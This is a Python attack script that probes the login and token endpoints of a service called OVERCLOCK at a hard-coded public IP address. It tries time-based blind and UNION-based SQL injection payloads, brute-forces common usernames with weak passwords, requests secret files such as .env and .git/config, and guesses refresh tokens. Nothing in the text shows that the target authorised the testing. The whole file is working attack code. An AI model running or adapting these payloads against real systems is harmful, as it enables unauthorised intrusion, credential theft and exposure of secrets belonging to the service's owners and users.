#!/usr/bin/env python3
"""Deeper probe of OVERCLOCK auth — look for entry point."""
import requests
import time
import sys

BASE = "http://54.151.159.120:8080"
s = requests.Session()

def go_login(username, password):
    resp = s.post(f"{BASE}/api/v1/auth/login", 
                  json={"username": username, "password": password},
                  timeout=10)
    return resp.status_code, resp.text

# 1. Time-based blind SQLi on login
print("=== TIME-BASED BLIND SQLi ===")
payloads = [
    ("admin' OR SLEEP(2)--", "x"),
    ("admin' OR (SELECT SLEEP(2))--", "x"),
    ("admin' AND (SELECT SLEEP(2))--", "x"),
    ("admin'||(SELECT SLEEP(2))--", "x"),
    ("admin' AND 1=(SELECT 1 FROM (SELECT SLEEP(2))x)--", "x"),
    ("admin' WAITFOR DELAY '00:00:02'--", "x"),  # MSSQL
    ("admin' AND 1=(SELECT COUNT(*) FROM generate_series(1,100000000))--", "x"),  # heavy query
    ("'; SELECT CASE WHEN 1=1 THEN pg_sleep(2) END--", "x"),
    ("admin\\", "x"),  # escape test
]
for u, p in payloads:
    start = time.time()
    sc, body = go_login(u, p)
    elapsed = time.time() - start
    if elapsed > 1.5:
        print(f"  DELAY {elapsed:.2f}s: username={u!r}")
    elif "error" in body.lower() and "invalid" not in body.lower():
        print(f"  DIFFERENT: {sc} {body[:200]}")

# 2. Try UNION-based extraction
print("\n=== UNION-BASED EXTRACTION ===")
union_payloads = [
    ("' UNION SELECT 1--", "x"),
    ("' UNION SELECT 1,2--", "x"),
    ("' UNION SELECT 1,2,3--", "x"),
    ("' UNION SELECT 1,2,3,4--", "x"),
    ("' UNION SELECT 1,2,3,4,5--", "x"),
    ("' UNION SELECT 1,2,3,4,5,6--", "x"),
    ("' UNION SELECT 1,2,3,4,5,6,7--", "x"),
    ("') UNION SELECT 1--", "x"),
    ("admin' UNION SELECT 'a','b','c','d','e','f'--", "x"),
]
for u, p in union_payloads:
    sc, body = go_login(u, p)
    if "invalid credentials" not in body.lower() and "invalid request" not in body.lower():
        print(f"  {u!r}: {sc} {body[:300]}")

# 3. Check for common usernames
print("\n=== COMMON USERNAMES ===")
common_users = [
    "admin", "administrator", "root", "user", "test", "demo", "guest",
    "cashier", "cashier1", "cashier_1", "manager", "storemanager", "staff",
    "overclock", "oc", "player", "member", "john", "jane",
    "alice", "bob", "charlie", "admin@overclock.local", 
    "0001", "1000", "1001", "2001", "1", "2", "3",
]
for user in common_users:
    for pw in [user, "password", "123456", "admin", "pass", "test", ""]:
        sc, body = go_login(user, pw)
        if "invalid credentials" not in body.lower():
            print(f"  FOUND: {user}:{pw} -> {sc} {body[:200]}")
            sys.exit(0)

# 4. Check for file disclosure
print("\n=== FILE DISCLOSURE ===")
files_to_check = [
    "/.env", "/.git/config", "/Caddyfile", "/Dockerfile", 
    "/docker-compose.yml", "/composer.json", "/index.php.bak",
    "/app/public/index.php.bak",
]
for f in files_to_check:
    resp = s.get(f"{BASE}{f}", timeout=5, allow_redirects=False)
    if resp.status_code == 200 and len(resp.text) > 10:
        print(f"  {f}: {resp.status_code} [{len(resp.text)}b]")
        print(f"    {resp.text[:300]}")

# 5. Try /api/v1/auth/refresh with predictable tokens
print("\n=== REFRESH TOKEN GUESSING ===")
token_formats = [
    "1", "admin", "cashier", "test", "guest",
    "00000000-0000-0000-0000-000000000001",
    "550e8400-e29b-41d4-a716-446655440000",
    "token_cashier_1",
    "refresh_token_admin",
]
for token in token_formats:
    resp = s.post(f"{BASE}/api/v1/auth/refresh",
                  json={"refresh_token": token}, timeout=10)
    if resp.status_code != 401 and "invalid" not in resp.text.lower():
        print(f"  FOUND: {token} -> {resp.status_code} {resp.text[:300]}")

print("\n=== DONE ===")
